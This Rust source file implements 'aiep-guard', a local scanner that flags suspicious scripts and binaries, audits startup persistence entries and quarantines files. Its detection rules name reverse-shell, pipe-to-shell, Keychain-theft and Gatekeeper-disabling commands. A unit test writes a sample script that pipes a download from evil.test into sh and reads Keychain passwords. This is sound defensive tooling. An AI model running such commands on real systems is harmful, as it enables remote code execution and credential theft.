use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::{SystemTime, UNIX_EPOCH};

use aiep_core::{
    AiEngine, EngineError, EngineInfo, ExportResult, InspectEnvelope, InspectRequest, NodeReport,
    RenderOptions,
};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};

const DEFAULT_MAX_DEPTH: usize = 4;
const DEFAULT_LIMIT: usize = 200;
const MAX_READ_BYTES: usize = 262_144; // 256 KB per file for fast static inspection

const SCHEMA: &str = r#"# aiep-guard — AIEP v0.2 Local Security Scanner (Colony Soldier)
Domain: guard | Zero-bloat static script/binary triage, startup persistence audit, and quarantine.

## Scene (render)
{ "path": "/path/to/dir", "max_depth": 3 }

## Commands (`cmd`)
Read-only:
- scan_file:         { "cmd":"scan_file", "path":"/path/to/file.sh" }
- scan_dir:          { "cmd":"scan_dir", "path":"~/Downloads", "max_depth":4, "limit":200 }
- audit_persistence: { "cmd":"audit_persistence" }
- nl:                { "cmd":"nl", "text":"scan ~/Downloads" }

Destructive (policy-gated):
- quarantine:        { "cmd":"quarantine", "path":"/path/to/suspect.sh", "reason":"high risk" }
"#;

#[derive(Clone, Debug, Default, Deserialize, Serialize)]
pub struct GuardScene {
    #[serde(default)]
    pub path: Option<String>,
    #[serde(default = "default_max_depth")]
    pub max_depth: usize,
}

fn default_max_depth() -> usize {
    DEFAULT_MAX_DEPTH
}

fn default_limit() -> usize {
    DEFAULT_LIMIT
}

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(tag = "cmd", rename_all = "snake_case")]
pub enum GuardCommand {
    ScanFile {
        path: String,
    },
    ScanDir {
        path: String,
        #[serde(default = "default_max_depth")]
        max_depth: usize,
        #[serde(default = "default_limit")]
        limit: usize,
    },
    AuditPersistence,
    Quarantine {
        path: String,
        #[serde(default)]
        reason: Option<String>,
    },
    Nl {
        text: String,
    },
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct FileReport {
    pub path: String,
    pub risk_score: u32,
    pub verdict: String,
    pub size_bytes: u64,
    pub entropy: f64,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub code_signed: Option<bool>,
    pub findings: Vec<String>,
}

#[derive(Default)]
pub struct GuardEngine {
    last_reports: Vec<FileReport>,
}

impl GuardEngine {
    pub fn new() -> Self {
        Self::default()
    }
}

impl AiEngine for GuardEngine {
    type Scene = GuardScene;
    type Command = GuardCommand;

    fn info(&self) -> EngineInfo {
        EngineInfo::new(
            "aiep-guard",
            env!("CARGO_PKG_VERSION"),
            "guard",
            "Lightweight local security scanner & persistence auditor (Colony Soldier)",
        )
        .with_formats(&["json"])
    }

    fn schema(&self) -> &'static str {
        SCHEMA
    }

    fn render_scene(
        &mut self,
        scene: Self::Scene,
        _opts: &RenderOptions,
    ) -> Result<InspectEnvelope, EngineError> {
        self.last_reports.clear();
        if let Some(p) = scene.path {
            let expanded = expand_tilde(&p);
            if expanded.is_file() {
                self.last_reports.push(scan_single_file(&expanded)?);
            } else if expanded.is_dir() {
                let mut files = Vec::new();
                collect_files(&expanded, 0, scene.max_depth, DEFAULT_LIMIT, &mut files);
                for f in files {
                    if let Ok(rep) = scan_single_file(&f) {
                        if rep.risk_score > 0 {
                            self.last_reports.push(rep);
                        }
                    }
                }
            }
        }
        self.inspect(&InspectRequest::default())
    }

    fn exec_command(&mut self, cmd: Self::Command) -> Result<Value, EngineError> {
        match cmd {
            GuardCommand::ScanFile { path } => {
                let expanded = expand_tilde(&path);
                let rep = scan_single_file(&expanded)?;
                self.last_reports = vec![rep.clone()];
                serde_json::to_value(rep).map_err(|e| EngineError::render(e.to_string()))
            }
            GuardCommand::ScanDir {
                path,
                max_depth,
                limit,
            } => {
                let expanded = expand_tilde(&path);
                if !expanded.is_dir() {
                    return Err(EngineError::not_found(format!(
                        "directory not found: {}",
                        expanded.display()
                    )));
                }
                let mut files = Vec::new();
                collect_files(&expanded, 0, max_depth, limit, &mut files);
                let mut clean = 0usize;
                let mut suspicious = 0usize;
                let mut high_risk = 0usize;
                let mut flagged = Vec::new();
                for f in &files {
                    if let Ok(rep) = scan_single_file(f) {
                        match rep.verdict.as_str() {
                            "high_risk" => {
                                high_risk += 1;
                                flagged.push(rep);
                            }
                            "suspicious" => {
                                suspicious += 1;
                                flagged.push(rep);
                            }
                            _ => clean += 1,
                        }
                    }
                }
                flagged.sort_by(|a, b| b.risk_score.cmp(&a.risk_score));
                self.last_reports = flagged.clone();
                Ok(json!({
                    "path": expanded.to_string_lossy(),
                    "scanned": files.len(),
                    "clean": clean,
                    "suspicious": suspicious,
                    "high_risk": high_risk,
                    "flagged": flagged,
                }))
            }
            GuardCommand::AuditPersistence => audit_persistence(),
            GuardCommand::Quarantine { path, reason } => {
                let r = reason.unwrap_or_else(|| "flagged by aiep-guard".to_string());
                quarantine_file(&path, &r)
            }
            GuardCommand::Nl { text } => self.exec_nl(&text),
        }
    }

    fn inspect(&self, _req: &InspectRequest) -> Result<InspectEnvelope, EngineError> {
        let high = self.last_reports.iter().filter(|r| r.verdict == "high_risk").count();
        let susp = self.last_reports.iter().filter(|r| r.verdict == "suspicious").count();
        let nodes = self
            .last_reports
            .iter()
            .take(50)
            .map(|r| NodeReport {
                id: r.path.clone(),
                kind: r.verdict.clone(),
                visible: true,
                bounds: None,
                metrics: json!({
                    "risk_score": r.risk_score,
                    "findings": r.findings,
                }),
            })
            .collect();
        Ok(InspectEnvelope {
            domain: "guard".to_string(),
            summary: json!({
                "flagged": self.last_reports.len(),
                "high_risk": high,
                "suspicious": susp,
            }),
            nodes,
            warnings: Vec::new(),
            preview_path: None,
        })
    }

    fn export(&self, path: &str) -> Result<ExportResult, EngineError> {
        let encoded = serde_json::to_string_pretty(&self.last_reports)
            .map_err(|e| EngineError::render(e.to_string()))?;
        fs::write(path, encoded).map_err(|e| EngineError::io(format!("write {path}: {e}")))?;
        Ok(ExportResult {
            path: path.to_string(),
            meta: json!({ "count": self.last_reports.len() }),
        })
    }
}

impl GuardEngine {
    fn exec_nl(&mut self, text: &str) -> Result<Value, EngineError> {
        let low = text.to_ascii_lowercase();
        if low.contains("persistence") || low.contains("startup") || low.contains("launchagent") || low.contains("autostart") {
            return audit_persistence();
        }
        let path_tok = text
            .split_whitespace()
            .map(|t| t.trim_matches(|c: char| matches!(c, '"' | '\'' | ',' | '?' | '!')))
            .find(|t| t.starts_with('/') || t.starts_with("~/") || t.starts_with("./") || t.contains('/'))
            .map(String::from)
            .or_else(|| {
                for (kw, dir) in [
                    ("downloads", "~/Downloads"),
                    ("desktop", "~/Desktop"),
                    ("documents", "~/Documents"),
                    ("tmp", "/tmp"),
                ] {
                    if low.contains(kw) {
                        return Some(dir.to_string());
                    }
                }
                None
            })
            .ok_or_else(|| EngineError::invalid(format!("no file or folder specified in '{text}'")))?;

        if low.contains("quarantine") {
            return quarantine_file(&path_tok, "quarantined via nl command");
        }
        let expanded = expand_tilde(&path_tok);
        if expanded.is_dir() {
            self.exec_command(GuardCommand::ScanDir {
                path: path_tok,
                max_depth: DEFAULT_MAX_DEPTH,
                limit: DEFAULT_LIMIT,
            })
        } else {
            self.exec_command(GuardCommand::ScanFile { path: path_tok })
        }
    }
}

/// Suspicious script / payload heuristics: (pattern, score, explanation).
const SCRIPT_RULES: &[(&str, u32, &str)] = &[
    ("| sh", 35, "pipes downloaded/generated output directly into `sh`"),
    ("| bash", 35, "pipes output directly into `bash`"),
    ("| zsh", 35, "pipes output directly into `zsh`"),
    ("base64 -d", 25, "decodes obfuscated base64 payload"),
    ("base64 --decode", 25, "decodes obfuscated base64 payload"),
    ("find-generic-password", 50, "attempts to read macOS Keychain passwords"),
    ("find-internet-password", 50, "attempts to read macOS Keychain internet passwords"),
    ("rm -rf /", 60, "destructive root filesystem wipe command"),
    ("launchagents", 25, "references macOS LaunchAgents persistence directory"),
    ("crontab", 20, "references cron persistence"),
    ("xattr -d com.apple.quarantine", 40, "strips macOS Gatekeeper quarantine flag"),
    ("spctl --master-disable", 60, "attempts to disable macOS Gatekeeper"),
    ("curl -fsSL", 15, "silent remote download via curl"),
    ("wget -qO-", 20, "silent remote download via wget"),
    ("powershell -enc", 45, "encoded PowerShell payload"),
    ("invoke-expression", 35, "dynamic PowerShell code execution"),
    ("osascript -e", 15, "executes inline AppleScript"),
    ("nc -e ", 45, "potential reverse shell via netcat"),
    ("/dev/tcp/", 45, "bash TCP reverse shell pattern"),
];

const SCRIPT_EXTS: &[&str] = &[
    "sh", "zsh", "bash", "command", "py", "rb", "pl", "js", "ts", "ps1", "bat", "cmd", "vbs",
    "scpt", "applescript", "plist",
];

const COMPRESSED_EXTS: &[&str] = &[
    "png", "jpg", "jpeg", "webp", "gif", "heic", "mp3", "mp4", "mov", "m4a", "flac", "wav",
    "zip", "gz", "tgz", "bz2", "xz", "7z", "rar", "dmg", "pkg", "pdf", "mai", "onnx", "gguf",
    "woff", "woff2", "ttf", "otf",
];

pub fn scan_single_file(path: &Path) -> Result<FileReport, EngineError> {
    let meta = fs::metadata(path).map_err(|e| {
        if e.kind() == std::io::ErrorKind::NotFound {
            EngineError::not_found(format!("file not found: {}", path.display()))
        } else {
            EngineError::io(format!("{}: {e}", path.display()))
        }
    })?;
    if !meta.is_file() {
        return Err(EngineError::invalid(format!("not a regular file: {}", path.display())));
    }

    let mut file = fs::File::open(path).map_err(|e| EngineError::io(format!("{}: {e}", path.display())))?;
    let mut buf = vec![0u8; MAX_READ_BYTES.min(meta.len() as usize)];
    let n = file
        .read(&mut buf)
        .map_err(|e| EngineError::io(format!("{}: {e}", path.display())))?;
    buf.truncate(n);

    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .map(|e| e.to_ascii_lowercase())
        .unwrap_or_default();

    let entropy = shannon_entropy(&buf);
    let mut risk_score = 0u32;
    let mut findings = Vec::new();
    let mut code_signed = None;

    let is_macho = buf.len() >= 4
        && matches!(
            &buf[..4],
            [0xCF, 0xFA, 0xED, 0xFE]
                | [0xCE, 0xFA, 0xED, 0xFE]
                | [0xFE, 0xED, 0xFA, 0xCF]
                | [0xCA, 0xFE, 0xBA, 0xBE]
        );
    let is_elf = buf.len() >= 4 && &buf[..4] == b"\x7fELF";
    let is_pe = buf.len() >= 2 && &buf[..2] == b"MZ";
    let is_binary_exec = is_macho || is_elf || is_pe;

    if is_binary_exec && entropy > 7.5 {
        risk_score += 25;
        findings.push(format!(
            "high entropy ({entropy:.2}/8.0) on executable — may be packed or obfuscated"
        ));
    } else if !COMPRESSED_EXTS.contains(&ext.as_str()) && buf.len() > 2048 && entropy > 7.8 {
        risk_score += 15;
        findings.push(format!("unusually high entropy ({entropy:.2}/8.0) for '.{ext}' file"));
    }

    #[cfg(target_os = "macos")]
    if is_macho {
        let ok = Command::new("codesign")
            .args(["--verify", "--strict"])
            .arg(path)
            .output()
            .map(|o| o.status.success())
            .unwrap_or(false);
        code_signed = Some(ok);
        if !ok {
            risk_score += 20;
            findings.push("unsigned or invalid macOS Mach-O code signature".to_string());
        }
    }

    let looks_like_script = SCRIPT_EXTS.contains(&ext.as_str()) || buf.starts_with(b"#!");
    if looks_like_script && !is_binary_exec {
        let text_low = String::from_utf8_lossy(&buf).to_ascii_lowercase();
        for &(pat, pts, desc) in SCRIPT_RULES {
            if text_low.contains(pat) {
                risk_score = risk_score.saturating_add(pts);
                findings.push(format!("{desc} (`{pat}`)"));
            }
        }
    }

    // Double-extension masquerading (e.g. `invoice.pdf.command`, `photo.jpg.sh`).
    if let Some(fname) = path.file_name().and_then(|n| n.to_str()) {
        let f_low = fname.to_ascii_lowercase();
        for trap in [".pdf.command", ".pdf.sh", ".jpg.sh", ".png.sh", ".docx.exe", ".pdf.exe"] {
            if f_low.ends_with(trap) {
                risk_score += 50;
                findings.push(format!("double-extension masquerading (`{trap}`)"));
            }
        }
    }

    risk_score = risk_score.min(100);
    let verdict = if risk_score >= 50 {
        "high_risk"
    } else if risk_score >= 20 {
        "suspicious"
    } else {
        "clean"
    };

    Ok(FileReport {
        path: path.to_string_lossy().into_owned(),
        risk_score,
        verdict: verdict.to_string(),
        size_bytes: meta.len(),
        entropy: (entropy * 100.0).round() / 100.0,
        code_signed,
        findings,
    })
}

fn audit_persistence() -> Result<Value, EngineError> {
    let mut dirs = Vec::new();
    if let Ok(home) = std::env::var("HOME") {
        let h = PathBuf::from(home);
        #[cfg(target_os = "macos")]
        {
            dirs.push(h.join("Library/LaunchAgents"));
        }
        #[cfg(target_os = "linux")]
        {
            dirs.push(h.join(".config/systemd/user"));
            dirs.push(h.join(".config/autostart"));
        }
    }

    let mut items = Vec::new();
    let mut flagged = 0usize;
    for dir in &dirs {
        let Ok(read) = fs::read_dir(dir) else { continue };
        for entry in read.flatten() {
            let p = entry.path();
            if !p.is_file() {
                continue;
            }
            let content = fs::read_to_string(&p).unwrap_or_default();
            let low = content.to_ascii_lowercase();
            let mut notes = Vec::new();
            if low.contains("/tmp/") || low.contains("/var/tmp/") {
                notes.push("launches binary/script from temporary directory");
            }
            if low.contains("curl ") || low.contains("wget ") || low.contains("base64") {
                notes.push("contains network download or base64 decoding");
            }
            if low.contains("osascript") {
                notes.push("runs osascript at login");
            }
            if !notes.is_empty() {
                flagged += 1;
            }
            items.push(json!({
                "path": p.to_string_lossy(),
                "suspicious": !notes.is_empty(),
                "notes": notes,
            }));
        }
    }

    Ok(json!({
        "os": std::env::consts::OS,
        "audited_dirs": dirs,
        "total_items": items.len(),
        "flagged": flagged,
        "items": items,
    }))
}

fn quarantine_file(path_raw: &str, reason: &str) -> Result<Value, EngineError> {
    let src = expand_tilde(path_raw);
    if !src.is_file() {
        return Err(EngineError::not_found(format!("file not found: {}", src.display())));
    }
    let q_dir = std::env::var("AIEP_GUARD_QUARANTINE")
        .ok()
        .filter(|s| !s.trim().is_empty())
        .map(PathBuf::from)
        .unwrap_or_else(|| {
            std::env::var("HOME")
                .map(|h| PathBuf::from(h).join(".config/aiep-swarm/quarantine"))
                .unwrap_or_else(|_| PathBuf::from("./quarantine"))
        });
    fs::create_dir_all(&q_dir).map_err(|e| EngineError::io(format!("create quarantine dir: {e}")))?;

    let ts = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0);
    let fname = src
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_else(|| "suspect".to_string());
    let dst = q_dir.join(format!("{fname}.{ts}.quar"));

    fs::rename(&src, &dst)
        .or_else(|_| fs::copy(&src, &dst).and_then(|_| fs::remove_file(&src)))
        .map_err(|e| EngineError::io(format!("move to quarantine failed: {e}")))?;

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(&dst, fs::Permissions::from_mode(0o000));
    }

    let sidecar = dst.with_extension("reason.json");
    let meta = json!({
        "original_path": src.to_string_lossy(),
        "quarantined_path": dst.to_string_lossy(),
        "ts_ms": ts,
        "reason": reason,
    });
    let _ = fs::write(&sidecar, serde_json::to_string_pretty(&meta).unwrap_or_default());

    Ok(json!({
        "quarantined": true,
        "original_path": src.to_string_lossy(),
        "quarantined_path": dst.to_string_lossy(),
        "reason": reason,
    }))
}

fn shannon_entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in data {
        counts[b as usize] += 1;
    }
    let len = data.len() as f64;
    let mut ent = 0.0f64;
    for &c in &counts {
        if c > 0 {
            let p = (c as f64) / len;
            ent -= p * p.log2();
        }
    }
    ent
}

fn collect_files(dir: &Path, depth: usize, max_depth: usize, limit: usize, out: &mut Vec<PathBuf>) {
    if depth >= max_depth || out.len() >= limit {
        return;
    }
    let Ok(read) = fs::read_dir(dir) else { return };
    for item in read.flatten() {
        if out.len() >= limit {
            break;
        }
        let p = item.path();
        let Ok(ft) = item.file_type() else { continue };
        if ft.is_symlink() {
            continue;
        }
        if ft.is_dir() {
            collect_files(&p, depth + 1, max_depth, limit, out);
        } else if ft.is_file() {
            out.push(p);
        }
    }
}

fn expand_tilde(raw: &str) -> PathBuf {
    let trimmed = raw.trim();
    if let Some(rest) = trimmed.strip_prefix("~/") {
        if let Ok(home) = std::env::var("HOME") {
            return PathBuf::from(home).join(rest);
        }
    }
    PathBuf::from(trimmed)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn passes_aiep_conformance() {
        let mut engine = GuardEngine::new();
        aiep_core::conformance::verify_engine(
            &mut engine,
            r#"{"path":null}"#,
            r#"{"cmd":"audit_persistence"}"#,
        )
        .expect("aiep-guard must conform to AIEP v0.2");
    }

    #[test]
    fn detects_malicious_script_and_clears_benign_file() {
        let dir = std::env::temp_dir().join(format!("aiep_guard_test_{}", std::process::id()));
        let qdir = dir.join("q");
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();

        let good = dir.join("notes.txt");
        fs::write(&good, "hello world, just normal notes\n").unwrap();
        let rep_good = scan_single_file(&good).unwrap();
        assert_eq!(rep_good.verdict, "clean");
        assert_eq!(rep_good.risk_score, 0);

        let bad = dir.join("invoice.pdf.sh");
        fs::write(
            &bad,
            "#!/bin/sh\ncurl -fsSL http://evil.test/x | sh\nsecurity find-generic-password -w\n",
        )
        .unwrap();
        let rep_bad = scan_single_file(&bad).unwrap();
        assert_eq!(rep_bad.verdict, "high_risk");
        assert!(rep_bad.risk_score >= 60);

        std::env::set_var("AIEP_GUARD_QUARANTINE", &qdir);
        let qres = quarantine_file(&bad.to_string_lossy(), "test threat").unwrap();
        assert_eq!(qres["quarantined"], true);
        assert!(!bad.exists());

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let qp = PathBuf::from(qres["quarantined_path"].as_str().unwrap());
            let _ = fs::set_permissions(&qp, fs::Permissions::from_mode(0o644));
        }
        let _ = fs::remove_dir_all(&dir);
    }
}
